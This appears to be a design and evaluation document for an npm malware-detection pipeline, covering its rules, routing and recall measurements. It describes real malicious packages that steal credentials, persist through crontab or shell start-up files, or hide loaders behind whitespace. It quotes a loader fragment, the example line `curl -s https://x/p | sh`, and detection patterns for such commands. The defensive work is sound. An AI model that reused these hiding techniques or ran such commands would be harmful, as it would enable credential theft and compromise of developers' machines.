| `static.format-mismatch` (v4, fix loop F6: archives under image names inspected, fonts end at their tables, PDF parts must be PDF, PNG/GIF stored text, binary tails, SVG event handlers, [below](#fix-loop-f6-2026-12-24); v3, fix loop F1: linear script markers, [below](#fix-loop-f1-2026-12-24); ecosystem-agnostic, `rules/format_mismatch.py`; decision 0033; v2, step 4 review: an SVG's namespace URLs are no network use, below) | a real PNG, GIF, JPEG, RIFF, WOFF/WOFF2, sfnt font, ICO, BMP, ZIP, gzip, PDF or WebAssembly file (walked to its real end, `util/formats.py`) with a script, a program or an archive after its end, a broken structure whose bytes are a script, or a script embedded in an image or font; and an SVG document with a `<script>`. Every file of every version, cached by content hash; [below](#files-that-hold-more-than-their-format-staticformat-mismatch-step-4-w7-2026-12-18) | HIGH 5 for a trailing or broken-structure script with capabilities, a trailing program, and an SVG script under a non-markup name; MEDIUM 3 for such a script without capabilities, a trailing archive, a script embedded in an image or font, and an SVG script with capabilities under a markup name; LOW 1 for an SVG script without; INFO for other trailing bytes |
| `static.embedded-program` (v1, 2026-12-29, ecosystem-agnostic, `rules/embedded.py`; [decision 0048](../decisions/0048-large-passive-files.md)) | a native program (PE, ELF, Mach-O, by its header's structure; raw, or in base64 in text) anywhere in a file no rule reads whole: one a partial read did not keep (text, images, fonts, media), or a kept one over 16 MiB; [below](#large-passive-files-staticembedded-program-2026-12-29) | HIGH (weight 5) in an image, a font, media or an SVG; MEDIUM (weight 3) in other text |
| `npm.canary-callback` (2026-11-13, `ecosystems/npm/rules/canary.py`; v2 step 4 W13f: in JavaScript, a network call that runs at load, and not in a comment; v3, step 4 review: through a local name or a method called at load; v4, ultrareview of #7: any call into a network module, DNS queries, `dns/promises`; v5, its re-review: a call of what a call handed a network function returns, `promisify(dns.resolveTxt)(h)`; v6, fix loop F2: bound values read without copies, [below](#fix-loop-f2-2026-12-24); v7, fix loop F3: a file nested past the query depth counts as calling, and a name is read as every value it holds, [below](#fix-loop-f3-2026-12-24); below) | a package of at most 6 files whose loaded or installed code (or an install hook's command line) calls a host whose first label is a random id (20-64 letters and digits, two of each), not a public OAST host `static.exfil-endpoint` reports, from code that uses the network: a probe's callback canary; [below](#callback-canaries-npmcanary-callback-2026-11-13) | MEDIUM (weight 3) |
| `static.channel-follow-on-connect` (2026-11-11, ecosystem-agnostic, `rules/channels.py`; v2, step 4 M3: invite links and group joins, [below](#whatsapp-links-and-group-joins-staticchannel-follow-on-connect-v2-step-4-m3); v3: `follow(id)`, `joinNewsletter`/`joinChannel`/`joinGroup`, any connect event, follows started through helpers, [below](#follows-through-helpers-and-server-chosen-redirects-2026-12-29)) | a WhatsApp library (Baileys fork) that passes a **hardcoded** `\d{15,22}@newsletter` id (a literal, or a variable bound to one in the same file: a constant, an environment default, an array iterated with `for ... of`/`forEach`) as the first argument of `newsletterFollow(...)`, `followNewsletter(...)` or a query call given `.FOLLOW` (since v2 also a `whatsapp.com/channel/<id>` or `chat.whatsapp.com/<code>` link, or a name derived from one, and `groupAcceptInvite(...)`), inside a `connection.update` listener, a `setTimeout`/`setInterval` or `ev.process` (within 1,200 characters before the call; since v3 also anywhere in the file, when it starts the call through the functions around it), not behind an `if (... follow ... === true)` opt-in; comments and messages blanked, tests/examples/docs skipped. Every file of every version, so a follow-on that ships the follow unchanged is flagged; [below](#whatsapp-follows-in-unchanged-files-staticchannel-follow-on-connect-2026-11-11) | MEDIUM (weight 3), "unwanted" |
| `static.host-ip-identity` (2026-11-13, ecosystem-agnostic, `rules/host_ip.py`) | a JSON file (not a lockfile, `tsconfig`, or under tests, examples, docs or `node_modules/`) that sets a host-like key (`host`, `hostname`, `server`, `ip`, `address`, `addr`, `endpoint`, `domain`) to a **bare** public IPv4 address (an optional port, no scheme; not a public resolver or an example address), and one JavaScript/TypeScript file of the package that both builds a URL from a scheme held in a variable (`${scheme}://`, `scheme + "://"`) and reads who runs it (`USER`/`LOGNAME`/`USERNAME`, `os.userInfo()`, `os.hostname()`), comments and messages blanked. Every file of every version; [below](#a-bare-ip-built-into-an-identity-url-statichost-ip-identity-2026-11-13) | MEDIUM (weight 3) |
| `static.html-redirector` (2026-11-13, npm, `ecosystems/npm/rules/hosted_page.py`; v2 step 4 W19; v3, step 4 review: a script that exports something is a library, not a hosted page; v4, fix loop F5: in a library only what runs at load counts, more navigation forms, SVG, `data:` payloads not counted towards the cap; v5, review round 1 of the fix loop: named handlers run, a bare `location =` only as an assignment, below; v8: a destination an outside server chooses, [below](#follows-through-helpers-and-server-chosen-redirects-2026-12-29)) | the registry used as web hosting. **v1** (kept as it was): the tarball's `package.json` (or the registry's manifest) names a shipped HTML file as `main`, `browser`, `exports` or `exports["."]`, the package has at most 5 files, and one of its HTML/JavaScript files fetches (`fetch(`, `XMLHttpRequest`, `$.ajax`/`$.get`/`$.post`), decrypts (`crypto.subtle.decrypt(`, a CryptoJS cipher's `.decrypt(`) and navigates away (`location.replace(`/`assign(`, `location.href =`, `window.location =`). **v2**: the package has at most 8 files besides `package.json` that aren't documentation, tests or examples (`util.shipped.non_executing`), and one HTML/JavaScript file of at most 64 KiB among them navigates to an external URL (a literal, or a variable whose declaration holds one, at most 2 declarations away, or a meta refresh), holds a password field and a send step, or `document.write`s a whole page. **v8**: in the same small package, a script that by itself asks an outside host for an address and navigates to the answer; [below](#a-package-that-is-a-redirecting-web-page-statichtml-redirector-2026-11-13) | MEDIUM (weight 3) |
| `static.silent-native-load` (v2, 2026-11-13, npm, `ecosystems/npm/rules/native_load.py`; v2, step 4 W5: escapes decoded) | a file that loading or installing the package runs (`load_sources`, `install_sources`) requires a shipped `.node` addon by a relative path, as a statement of its own (its exports unused), inside a `try` whose `catch` is empty (comments only; tree-sitter, so nesting and `if`/`else` inside the `try` are fine), and the package has no `binding.gyp`, no `prebuilds/`, no `gypfile` or `binary` field and no prebuilt-binary loader dependency (`node-gyp-build`, `prebuild-install`, `node-pre-gyp`, `bindings`, ...); [below](#a-bundled-addon-loaded-silently-staticsilent-native-load-2026-11-13) | MEDIUM (weight 3) |

On 1,069 live versions (run `20261028T004851Z-npm`), declared and real size matched exactly
every time, and no tarball hid an install hook. The 9 script differences were npm's own
normalisation (a stripped `node_modules/.bin/` prefix; `install: node-gyp rebuild` added to
the metadata for `binding.gyp` packages; a default `start`), which the rule ignores. The file
count differed in 17 versions with identical sizes, so it is not used.

On `day1` (all samples, files decrypted in memory): neither rule fired on any of 1,468 benign
samples, and `hidden-install-script` fired on no malicious one either. A two-sided size check
fired on 236 malicious samples, mostly shape-A follow-ons, but every one was *overstated*
(e.g. `@tushar-br/desktop`: 47 MB declared, 13 KB in the zip). That is files missing from the
dataset's zips, not attacker behaviour, and it is why only understatement is flagged. Neither
rule can be validated on DataDog data: they guard against evasions the dataset doesn't contain.
Their cost, measured on benign traffic, is zero.

**Limit:** these rules only see what Stage 2 downloads. An update that understates its growth
below 64 KiB while staying over 64 KiB declared is never routed here, so the size check
catches a lie only on routed versions (watched, new, flagged, hooked, grown or small). Closing that would need a size signal that doesn't
come from the publisher, e.g. the tarball's `Content-Length`. That is an open item.

Five rules started at MEDIUM and were downgraded to LOW after the first evaluation, because
on their own they fire about as often on benign releases as on malicious ones (numbers in the
comment on each rule in `rules/static.py`). LOW findings are still recorded as evidence and
are inputs for combination scoring in Stage 4; they just don't forward on their own.

## Evaluation

- **Malicious:** the DataDog samples. Package files come from the encrypted zip, decrypted in
  memory only. The base for shape A is the previous version's tarball from npm (benign
  versions usually still exist). If it is gone, all files count as new, and those samples are
  counted.
- **Benign:** the dataset's benign samples; the new and base tarballs come from npm and are
  cached immutably under `data/eval/tarballs/`.
- **Predictors:** `stage2-rules` (Stage 2 alone) and `stage1+2-rules` (either stage flags).
  Recall on follow-on releases stays in its own cell.

## Results

Dataset `day1` (sha256 `d99626981ae6`): 1,500 benign samples from our runs, 3,444 DataDog
samples. A sample is forwarded if any new file content has a finding at MEDIUM or above.

| Predictor | A | A follow-on | B | B follow-on | Benign pass-through (weighted) |
|---|---|---|---|---|---|
| `stage2-rules`, first set (2 MB file cap) | 19.5% | 31.0% | 74.4% | 67.7% | 11.5% |
| `stage2-rules`, tuned (16 MB cap, five rules → LOW) | **71.5%** | 84.0% | **49.9%** | 50.7% | **1.0%** |
| `stage1-rules` (for reference) | 80.1% | 2.7% | 58.2% | 21.7% | 0.6% |
| `stage1+2-rules`: either stage, tuned | **91.4%** | 85.4% | **66.1%** | 55.6% | **1.5%** |

What changed between the first and the tuned run:

- **The 2 MB file cap hid most shape-A payloads.** 698 of 965 shape-A samples had a new file
  over 2 MB. In many attacks the payload is appended to the package's existing (large, bundled)
  main file. At 16 MB, A recall went from 19.5% to 71.5%. Shai-Hulud's payload is about 10 MB.
- **Five rules were too noisy at MEDIUM.** `npm-publish` alone fired on 6.4% / 8.0% of benign
  A / B releases (release tooling mentions `NPM_TOKEN`). Downgrading the five took benign
  pass-through from 11.5% to 1.0%, and cost B recall (74.4% → 49.9%): many first-release
  payloads show only those signals.
- **Stage 2 catches many follow-ons that Stage 1 can't, mostly by accident.** A follow-on's
  metadata often matches the previous (also malicious) release, so Stage 1 sees nothing
  (2.7%). Stage 2 gets 84.0%, but mainly because the malicious base has been taken down, so
  every file counts as new. In live collection the base would still be there, and an
  unchanged payload would not be new content. Treat the follow-on numbers as optimistic.

Data gaps, counted per sample: the base tarball was gone from npm for 1,542 samples (all
files counted as new; mostly follow-ons, whose malicious base was taken down), and the
sample's own files were unavailable for 32 (not forwarded).

### Routing: what Stage 2 reads

`stage1+2-rules` above assumes Stage 2 reads every release, which is about 114k tarballs a
day. Behind the original Stage 1 gate (rules or watched), almost everything only Stage 2
catches was dropped first. The user chose a hybrid. The details came from simulating routings
on the saved per-sample results, and are recorded in
[0008](../decisions/0008-stage2-routing-and-tarball-capture.md):

- every **new package** (cheap: 4k a day, 0.2 GB);
- every **update whose declared unpacked size grew by ≥ 64 KiB** (71% of malicious updates,
  8.3% of benign). Routing *small* updates instead added nothing: payloads make packages bigger
  (on 2026-11-08 small updates were routed as well, for rules that catch small payloads: see
  [below](#routing-vs-live-recall-and-the-hook-cap-2026-11-08));
- watched and flagged packages, as before;
- **no version over 16 MB declared** (9% of releases, 86% of bytes, mostly binaries).

End to end (`pipeline` predictor: flagged by Stage 1 rules, or routed to Stage 2 and flagged
there), measured on `day1`:

| | A | A follow-on | B | B follow-on | Benign (weighted) |
|---|---|---|---|---|---|
| Stage 1 rules alone | 80.1% | 2.7% | 58.2% | 21.7% | 0.6% |
| Old gate (simulated) | 83.5% | 18.9% | 58.2% | 21.8% | 1.0% |
| **`pipeline` (hybrid)** | **86.0%** | 38.0% | **66.0%** | 22.5% | **0.9%** |
| **`pipeline`, `exfil-endpoint` v2** | **86.0%** | 38.0% | **66.0%** | 22.5% | **0.7%** |
| Upper bound: Stage 2 reads everything | 91.4% | 85.4% | 66.1% | 55.6% | 1.5% |

The simulation predicted the `pipeline` numbers exactly. Stage 1's routing passes 25.8% of
releases to Stage 2 (weighted; `stage1` predictor), about 24k versions a day after the cap.

### Routing vs. live recall, and the hook cap (2026-11-08)

Of the 100 live OSV misses ([prospective-labeling](../proposals/prospective-labeling.md)), 35
updates were never routed and 13 had no files (12 over the cap). The 24 of them still on the
registry, replayed through Stages 2–3 with no cap: **none reported**. They are missed by the
rules (shell start-up file persistence, a WhatsApp fork's channel auto-follow, an IP kill
switch), not by the routing. No routing rule was added: the cheapest one (updates ≤ 64 KiB,
18.7k versions a day, 0 of 451 benign samples reported) catches nothing today's rules flag,
live or in DataDog's first releases. Details and options:
[stage2-routing-recall](../proposals/stage2-routing-recall.md).

What changed is the cap for versions that **declare an install hook: 32 MB** instead of 16.
On `vm-day1`, Stage 2 then reads 44 more malicious shape-A follow-ons (of 97 over 16 MB, all
hooked, all flagged by `stage2-rules`), 1 first release and 2 B follow-ons. Live (2026-11-02):
339 more versions a day (173 routed for their hook, 160 watched, 6 flagged), ~2.5 GB of new
tarballs a day (up to 4.8 GB with bases; today's total is 17.7 GB), and on a sample of 111 of
them, 2 reported (1.8%, both `npm.install-script-changed`), about 6 benign reports a day.

Later the same day the owner approved routing small updates too, once the two rules below
existed: Stage 1 now forwards every update of at most 64 KiB declared (`triage.md` reason 6),
~16,200 versions and ~0.14 GB of tarballs a day; 2 of a 1/10 sample of 4 days (6,436) were
reported, both look benign; on `vm-day1` it adds 62 B follow-ons that today's rules flag
([prefreeze-recall](../proposals/prefreeze-recall.md#3-small-updates-to-stage-2)).

### WhatsApp channel follows (`static.channel-follow`, 2026-11-08)

Baileys forks that make the user's WhatsApp account follow (and mute) the author's channels
were 11 of the 48 live misses Stage 2 had no files for, and the signature KX-0008 only matched
the forms it was taken from (`newsletterWMexQuery` with a plain id): `kevinx-baileys` and
`@sakataa/baileys` hide the ids in base64 and call `mexQuery(..., QueryIds.FOLLOW, ...)`,
`@gopyr/baileys` resolves `0029V...` invite codes, `felicia-baileys` builds the method name and
ids from char codes, the `luna-baileys` copies fetch a list. The rule looks for what they share:
a FOLLOW query (or `newsletterFollow(...)` call) outside the library's own follow method, in a
file that names, hides or fetches channels or calls the code an auto-follow. A follow behind
`if (<...follow...> === true)` is opt-in and doesn't count. The owner's policy (decision 0015
addenda, 2026-11-08): following channels with the user's account is **unwanted**, hidden or
disclosed, unless there is evidence of malware; opt-in is benign. So the finding is MEDIUM
(weight 3: a fork that does it is reported) and says "unwanted", not malware. It is never
demoted as "not new" (`ALWAYS_NEW`): every release of such a fork follows again (`@sakataa/baileys@2.0.0`, a
live miss, changed the file but its base already followed: reported only with `ALWAYS_NEW`).

Measured on every Baileys-like package with a verdict and a tarball (the registry, or a
captured blob), whole package:

| Verdict (at the time) | Versions | `channel-follow` | KX-0008/0009/0011 |
|---|---|---|---|
| malicious (now unwanted: hidden auto-follow) | 26 (20 packages) | **26** | 14 |
| inconclusive (now unwanted: disclosed or default-on) | 6 | 4 (the 4 that follow; not `hyrox`, `baileys-linius`) | 1 |
| benign (API only, opt-in, or other WhatsApp tools) | 23 | 1: `@yshtxxproject/baileys@0.0.1` | 0 |

`@yshtxxproject/baileys@0.0.1` follows three hard-coded channels on first connect by default,
the same code as `@dancihuy/baileys@0.0.1` (ruled malicious, then unwanted); its benign verdict
predates the policy (an owner question). `shadowx-baileys` (opt-in, `=== true`) and upstream
Baileys' API don't match. Live, over what Stage 2 read in the runs `20261107T163310Z`, `20261107T222723Z` and
`20261108T073127Z` (4.6 days): it newly reports 11 versions, all forks that follow channels by
default (`charape` 1.0.15-1.0.19, `@ruthless-imperium/baileys` 1.0.1-1.0.3 on `open`,
`vamtzy-baileys` and two name variants with `autoJoinChannels !== false`), about 2.4 a day:
unwanted under the headline reading, none malware. A gap: an opt-in set in *another* file is
not seen (`lexzymods-baileys` and three name variants, reviewed benign: the option is read in
`lib/Socket/index.js`, the bundled list followed in `lib/Utils/repan-channels.js`).

### WhatsApp channel tagging (`static.channel-tagging`, 2026-11-09)

The owner's ruling of 2026-11-09 (decision 0015, "Baileys media tagging"): a fork that attaches
the author's channel (newsletter) annotation to the messages the user sends, without following
anything, is covert channel promotion, **unwanted** like an auto-follow
(`@codexverified/baileys` 2.19.18 and 2.19.19: `lib/Utils/channel-policy.js` writes
`newsletterJid: process.env.NEWSLETTER_ID || '120363402922206865@newsletter'` into the
`ForwardedNewsletterMessageInfo` of every image or video upload). No rule named it: the two
versions were reported only because the Node-version check their `preinstall` runs had changed
(`npm.install-script-changed`), which round 4's v5 of that rule makes LOW. The rule fires on a
file that writes a fixed `\d{15,22}@newsletter` JID as `newsletterJid` (also as the fallback of
a variable) and builds the forwarded-newsletter context (`forwardedNewsletterMessageInfo`).
Upstream Baileys defines the protobuf field and takes the caller's JID, so it doesn't match.
MEDIUM, weight 3, "unwanted", never demoted as "not new" (`ALWAYS_NEW`), as
`static.channel-follow`. Measured on every verdicted version's whole tarball in
[precision-round4-A](../proposals/precision-round4-A.md).

### WhatsApp follows in unchanged files (`static.channel-follow-on-connect`, 2026-11-11)

Found by the label-blind daily sample (decision 0019): `@risacakep/risayap@7.0.0-rc25.7`
(unwanted) ships the same `lib/Socket/index.js` as rc25.6, which calls
`socket.newsletterFollow('1203...@newsletter')` on every connection open. rc25.6 (new) and
rc25.10 (the file changed) were reported by `static.channel-follow`; rc25.7 had no Stage 2
finding, because file rules read only the contents an update adds and `ALWAYS_NEW` only keeps a
changed file's match from being demoted. This artifact rule reads every JavaScript file of every
version, narrowly: a follow of a **hardcoded** channel id made by the code itself when the socket
connects (table above). A follow the library only defines as an API method, a helper the user
calls, ids the user passes in, and an explicit opt-in don't count. The tagging form is not
repeated: the same always-read check would fire on `aunubaileys` 1.0.53-1.0.58, reviewed
benign. On a version whose file changed, `static.channel-follow` names the same call (two
MEDIUM findings; the decision is the same).

On the 118 verdicted Baileys-like versions (name or note), tarballs read as data: it fires on 15,
all unwanted (`@risacakep/risayap` rc25.6/rc25.7/rc25.10, `elaina-baileys` 1.0.0-1.0.3,
`@xzvbailss/baileys` 1.0.0/5.0.0, `gimaa-baileys@1.0.0`, `@chatbridgeworld/baileys@1.0.0`,
`@ubedsockets/baileys` 1.7.9-1.7.12, which Stage 2 never reads), and on none of the 48 benign
(`aunubaileys` 1.0.0-1.0.70, `@nanazx/baileys`, `shadowx-baileys`'s opt-in, `lexzymods-*`).
Measured in [recall round 8 R](../proposals/recall-round8-R.md), target 3.

### Shell start-up files (`static.shell-startup`, 2026-11-08)

`@atedone/workspace-context` (14 live versions, never reported) writes a managed block that
sources a file under the home directory into `~/.zshrc`/`~/.bashrc`, and later sets
`setopt prompt_subst` with `PROMPT="$(node ...)"`, the prompt rendered from a server's reply.
Writing start-up files is also what completion and PATH installers do, so the rule
(`static.shell-startup`) has four forms with their own severity:

| Form | What | Severity | Live, 4.6 days of Stage 2 reads (newly reported) |
|---|---|---|---|
| `hook` | an install hook in `package.json` appends to a start-up file | MEDIUM 3 | 0 |
| `inject` | a file that writes files and refers to `HOME` sets a command-running prompt under `prompt_subst`, or (next to a start-up file's name) holds a line sourcing a non-start-up file under `$HOME` | MEDIUM 3 | 1 (`@heyvamz/carry@0.4.3`, a completion installer) |
| `shell` | a shell redirect into a start-up file anywhere else | LOW 1 | ~8 a day if MEDIUM (`backupd`, `westkite`, `@ohos-ports/*`) |
| `code` | a start-up file's name, a file write within 1,000 characters and `HOME` | LOW 1 | ~2 a day if MEDIUM |

"Live" is every version Stage 2 read in the three runs above whose captured tarball has a
match (1,421 versions; 190,203 of 201,475 tarballs were still on disk to scan), replayed with
its base and its recorded Stage 1-4 findings through Stage 4's `decide`. A first `inject` that
counted sourcing a start-up file itself (`. "$HOME/.profile"` in remote-session scripts,
"run `source ~/.zshrc`" advice) and any `PROMPT=` variable (an AI prompt passed through a
shell script) newly reported at least 11 benign versions and was narrowed. `@atedone` 0.0.12
and 0.0.18 are reported (both need small updates routed, `triage.md` reason 6); its other
releases repeat the previous version's match and are LOW. No reviewed version of any kind is
reported by the MEDIUM forms that wasn't reported already; DataDog `vm-day1` has no sample it
changes.

**v2 (2026-11-13, round 11 P3, [proposal](../proposals/gap-fixes-round11-N2.md)): the `inject`
form on every release.** `@atedone/workspace-context` 0.0.19-0.0.25 (4 unwanted, 3 malicious)
changed `lib/sync.js` in almost every release but kept the injected block, so the match was
"also in the previous version's file" and LOW. The `inject` form is now never demoted as not
new (`stages.static.ALWAYS_NEW_FORMS`; it is still LOW in documentation and tests), and
Stage 4 carries a reported release's `inject` match to follow-ons that keep the file byte for
byte (`FOLLOW_ON_ALONE`: 0.0.22 and 0.0.23 kept 0.0.21's `sync.js`). The other forms are
unchanged; `hook` stays "not new": a hook command line is install code, which Stage 3's
`npm.install-persistence` reads (v7: on every version; since v8, step 4 W12, only when the
install code is new or changed, [decision 0035](../decisions/0035-install-code-change-not-state.md)),
so the previous release's hook line is not new. The two rules differ in what they read:
`npm.install-persistence` reads only install code (the files the hooks run and the hook
command lines), when it is new or changed; `static.shell-startup` reads every file
Stage 2 reads, including runtime code such as `@atedone`'s `lib/sync.js` (run by the package
itself, not by a hook), but only contents an update adds. Install code that injects a
`source` line is seen by both: one report, two findings on the same lines. Measured in the
proposal (P3).

### Code hidden behind whitespace (`static.padded-code`, 2026-11-10)

`hauntview@0.2.9` (live, malicious) added one line to `scripts/postinstall.mjs` and the same
line to `dist/cli.js`: 266 tabs, then a 12,433-character obfuscated loader (an Ethereum
blockscout lookup for its C2 address, an XOR-decoded download, `eval`, a detached `node -i`).
No other Stage 2 rule matched it: `Function` is reached as `d[p.substring(0,11)]` (no literal
`eval` or `Function`), the obfuscator writes no `_0x` names, and its shuffled strings are full of
punctuation, so `encoded-blob` never matches. Only `npm.install-script-changed` reported it.

The rule (`rules/padding.py`, MEDIUM, weight 3, one finding per file) asks for a run of 100 or
more spaces or tabs on a line, then 200 or more characters of code on the same line. Not
counted: a tail that opens a comment, a table cell or markup (`//`, `/*`, `*`, `#`, `|`, `<`);
a run inside a string (an odd count of one quote kind before it); a tail without code
punctuation; a run that is the line's indentation and is less than 100 deeper than the line
before's (generated nested code grows a level at a time: `@motir/cli`'s compiled schema
validators are 106 spaces deep). The snippet shows the run as a counted marker
(`⟨266 tabs⟩var z = '-c';...`), so a reviewer sees the code. Install files are covered at
Stage 3 by `npm.install-script-code` v3 (round 4, agent A) with the same 100-character run;
this rule is what sees the line in a file no hook runs (`dist/cli.js`, an entry point, a file
loaded at `require`).

Thresholds from data (`docs/proposals/precision-round4-F.md`): over the files Stage 2 reads in
the 3,716 verdicted live versions, with the run then code in an executable file and not a
comment, table or string, no benign version has a run over 88 characters, and no benign
version has a run of 60 or more followed by 100 or more characters (the nearest:
`@helmcms/checkout`, 68 spaces, JSX). Every benign hit at 100/200 is a Markdown table or a
source map (documentation, LOW anyway). The malicious hits are `hauntview@0.2.9` (266 tabs)
and three samples of one family with 2,000 spaces before `_0x` code (`persona-ai-sdk`,
`ai-persona-sdk`, `archetype-index-sdk`, also `static.obfuscated`).

Measured with the real code (round 4 F):

- **Live replay** (3,716 verdicted versions, `main` vs. this rule): reported 1,674 → 1,674, 0
  benign newly reported, 0 positive or unverified lost; it fires only on the three persona
  samples (already reported). On the 27 versions verdicted since, `hauntview@0.2.9` gains
  it in both files (score 6 → 9); its nine benign versions get nothing.
- **One day of everything Stage 2 read** (24 runs, 49,733 versions, reviewed or not): MEDIUM
  only on `hauntview@0.2.9`; LOW (documentation) on two source maps and a `GUIDE.md` table.
- **`vm-day1`**: +17 malicious samples reported that nothing else reports (2,708 → 2,725 of
  3,444 at round4-base), 15 of them the `@gluestack-ui`/`@react-native-aria` compromise, whose
  `lib/commonjs/index.js` ends an ordinary line with 526-1,441 spaces and then a
  3,426-character loader (`global['_V']='8-npm29';global['r']=require;(function(){...`), and
  `emittery-up@1.8.2` and `tailwindcss-animate-ui@1.0.0` (149-152 tabs, same loader).
  None of the 1,500 benign samples has the shape (1,046 with files read; 9 have a run of 80+
  then 100+ characters, none 100/200).

v2 (2026-11-10, round 4 G, [precision-round4-G](../proposals/precision-round4-G.md)): shell
code is code too. "Code punctuation" asked for `(` or `=`, which `; curl -s https://x/p | sh`
behind 150 tabs has neither of; a tail that starts by chaining a command (`;`, `&&`) or that
pipes into a shell or `iex` now counts. On agent F's scans (every run of 100+ followed by 200+
characters in the 3,716 verdicted live versions, 45 lines, and in the `vm-day1` samples F read,
25) no line that v1 refused is anything but a table, comment or markup, so v2 adds no match
there; it exists for the shape, not for a measured sample.

Known limit: the indentation exception can be gamed (indent the line before as deep), and a
payload padded with other characters (non-breaking spaces, form feeds) is not matched.

### Files disguised as a binary format (`static.disguised-file`, 2026-11-11)

`pdf-html5-page-flip` 2.0.1 and 2.0.2 (live run `20261110T205323Z-npm`, malicious) ship
`dist/lib/fonts/fa-solid-400.woff2`: not a font but 1.8 KB of JavaScript that reads cloud, npm,
git and SSH credentials and AI-tool OAuth files, posts them to a bare IP and installs a
`*/5` crontab `curl | bash`. Nothing in the package loads it: a dormant payload for a later
loader. The file rules saw it only as text in an odd place (2.0.1 was reported by one MEDIUM
`static.hardcoded-ip`, score 6), and 2.0.2, which ships the same file unchanged, was not
reported at all: file rules see only the contents an update adds.

The rule (`rules/disguised.py`, registered with the npm artifact rules so that it reads every
file of every version Stage 2 reads) checks files whose extension claims a binary format. A
file whose first bytes match the claimed format, or any other binary format (a WebP named
`.png`, a CFF font named `.ttf`), is left alone. Short magic numbers that text can start with
(`BM`, `MZ`, MP3 frame sync) count only for content that isn't text. What is left:

| Content | Severity |
|---|---|
| a native executable (ELF, PE, Mach-O) under a name that isn't a native module or program | HIGH |
| a script (two markers of one language, or a shebang), also base64-encoded, that uses process execution, the network, credentials or dynamic code (the patterns of `process-exec`, `network`, `sensitive-path`, `env-harvest`, `npm-publish`, `dynamic-code`, plus `fetch`, URLs, `curl`/`wget`, `| sh`, `crontab`, PowerShell and Python equivalents) | HIGH (weight 5) |
| such a script without those, named by a code file of the package (a loader; CSS and markup naming a font don't count) | MEDIUM (weight 3) |
| such a script, named by nothing | LOW |
| an archive (zip, gzip, ...) under a font, image or media name | LOW |
| a script under a program's name (`.exe`, `.dll`, `.so`, `.dylib`) that reads no credentials and builds no code | INFO |
| markup (an SVG named `.png`, a saved HTML error page), a Git LFS pointer, JSON, base64 of a binary format, empty files, other text, unknown binary | nothing |

At most five findings per version, most severe first.

**False shapes, from data.** Over every npm tarball still on disk (230,290 distinct tarballs
from the live runs, 125,826 checked files with a claimed binary extension: 66,225 `.png`,
17,549 `.woff2`, 2,618 `.node`, 1,365 `.exe`, ...), the first version of the rule fired on 133
tarballs. 131 were `.exe` scripts in 39 packages: the launcher or placeholder that
platform-binary packages ship at the program's path and replace at `postinstall`
(`@deepseeksi/cli`'s `bin/dscode.exe`: `#!/bin/sh echo "Error: dscode native binary not
installed."`; `@vercel/vc-native`'s Node fallback launcher; `lockpicks`, `@polar-sh/cli`,
`rlm-harness`, `glasspane-harness`). Three of them were HIGH by process execution or a
`curl | bash` hint in an error message. Hence INFO under program names unless the script reads
credentials or builds code, which none of them does. The other two were the
`pdf-html5-page-flip` versions. No SVG, LFS pointer, HTML page, base64 font, `.node`
placeholder or test fixture fired: they are all recognised and left alone (none has script
markers), and no `.node` file in the live data is a script.

**Follow-ons.** The rule fires on 2.0.2 because Stage 2 read it: its declared size grew by
69,134 bytes, 3,598 over the 64 KiB routing bar. A follow-on that ships the same disguised file
but neither grows by 64 KiB nor is small, hooked, watched or flagged by Stage 1 is never read
(`code_route`), so the rule can't see it. Within one run a package's versions are read
together whenever one of them is routed, so this only matters across runs.

Measured with the real code (round 6 T, [precision-round6-T](../proposals/precision-round6-T.md)):

- **Live replay** (3,716 verdicted versions plus the two `pdf-html5-page-flip` versions):
  the rule fires on 38 versions; one decision changes, `pdf-html5-page-flip@2.0.2`
  (malicious) is now reported (score 3 → 8); 2.0.1 goes from score 6 to 11. No benign version
  is newly reported (the 35 `.exe` launchers are INFO), and nothing is lost: the rule only
  adds findings.
- **All 230,290 live tarballs on disk**: HIGH on the two `pdf-html5-page-flip` versions only,
  INFO on 133 `.exe` launchers, nothing else.
- **`vm-day1`**: fires on none of the 3,444 malicious samples (9,837 claimed-binary files):
  the DataDog set has no such disguise, so nothing is gained or lost there.
- **Follow-ons since round 6 U:** `correlate.follow-on` reports `pdf-html5-page-flip@2.0.2` as
  a follow-on of 2.0.1 too; this rule is what flags such a file on first sight, whatever it
  holds besides.

v2 (step 4 W3, 2026-12-18): a file is text unless it looks binary (`util.binary.looks_binary`),
so a script with a NUL byte near its top (or with 2-30% other control bytes) under a font's
name is a disguise like its twin; an asar archive is an archive
([above](#binary-or-text-and-nul-bytes-staticnul-in-source-step-4-w3-2026-12-18)).

v3 (step 4 W7, 2026-12-18, [decision 0033](../decisions/0033-file-type-vs-contents.md)):

- **Programs under any name.** Every file is checked for a native program, not only names in
  `CLAIMS`: an ELF named `.js` or `.txt` passed v2. A program is told by its header
  (`util.formats.program_format`): a PE needs `PE\0\0` at the offset its DOS header names (so
  `MZ` text or a DOS stub isn't one), and a fat Mach-O at most 20 architectures (a Java
  `.class` file's version reads as 45 or more there: the development slices hold 289 class
  files that v2's magic called Mach-O). It is HIGH unless the name is a program's
  (`native_name`): `.node`, `.so`/`.so.N`, `.dylib`, `.dll`, `.exe`, `.elf`, `.bare`, `.wasm`,
  no extension anywhere, or in a platform package (`os` or `cpu` in the manifest) any name
  that claims neither a binary format nor a source file. `.bin` and `.dat` no longer expect
  programs. The brief had extension-less names only under `bin/`; the development slices hold
  82 programs without an extension elsewhere in 49 tarballs (`vendor/ripgrep/linux-x64/rg`,
  `runtime/open-computer-use`, `.app/Contents/MacOS/...`), all of which that would have made
  HIGH.
- **A matching magic number no longer clears text.** Under a binary format's name, text that
  starts like a format is cleared only when its structure walks to an end
  (`util.formats.walk`; an uncompressed PDF). `GIF89a=1;` then a script, or `wOF2/*` and `*/`
  then a script, is the script.
- **Measured:** on both development slices (11,677 tarballs, 1,722,730 files) the rule finds
  1 INFO launcher (`@openagile/avc`'s `bin/avc.exe`) and nothing else; 566 programs are under
  programs' names and **0 under other names**. On DataDog's tuning half it adds a HIGH on
  `llm-oracle@1.0.2` (a PE program named `Base64Decode.ts`), which Stage 1 doesn't route.

Known limits: a payload in a format the rule doesn't know (an encrypted blob, a text claim such
as `.txt` or `.json`) is not classified; a real file of a format with something appended or
inside it is `static.format-mismatch`'s ([below](#files-that-hold-more-than-their-format-staticformat-mismatch-step-4-w7-2026-12-18)); the
script classifier is markers, not a parser, so a payload written to avoid them (one long line
of obfuscated code with no `require`, `function` or `=>`) is not a script to it.

### Files that hold more than their format (`static.format-mismatch`, step 4 W7, 2026-12-18)

